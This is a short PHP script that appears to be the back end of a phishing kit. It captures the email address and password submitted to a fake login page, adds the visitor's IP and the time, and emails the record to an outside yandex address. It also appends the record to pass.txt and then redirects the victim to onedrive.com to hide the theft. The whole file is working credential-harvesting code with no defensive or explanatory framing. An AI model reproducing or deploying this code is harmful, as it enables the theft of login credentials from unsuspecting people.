<?php
    if (isset($_POST['email']) && isset($_POST['password'])){
     $email = $_POST['email'];
     $password = $_POST['password'];
$data ='------=====HACKED BY Hephzibar========--------'."\n";

//$data .=$_POST['']."\n";
$data .='Email ID='.""; $data .=$email."\n";
$data .='Email Password='.""; $data .=$password."\n";
$data .='IP='.""; $data .=$_SERVER["REMOTE_ADDR"]."\n";
$data .='Date='.""; $data .=date("m/d/y G.i:s", time())."\n";
//$data .=$_POST['']."\n";
$data .='------=====SECU Login Page========--------'."\n";
$data .='------=====SECU Logins========--------'."\n";


$file ="pass.txt";

$to="v4rgas.edwin@yandex.com";
$subject = "Exel Log";
$headers = "From: Exel Logins<new@mail.com>\n";
$headers .= "MIME-Version: 1.0\n";
mail($to,$subject,$data,$headers);

header("Location: https://onedrive.com");


$fp = fopen($file, "a") or die("Couldn't open $file for writing!");
fwrite($fp, $data) or die("Couldn't write values to file!");
fclose($fp);
    }



    ?>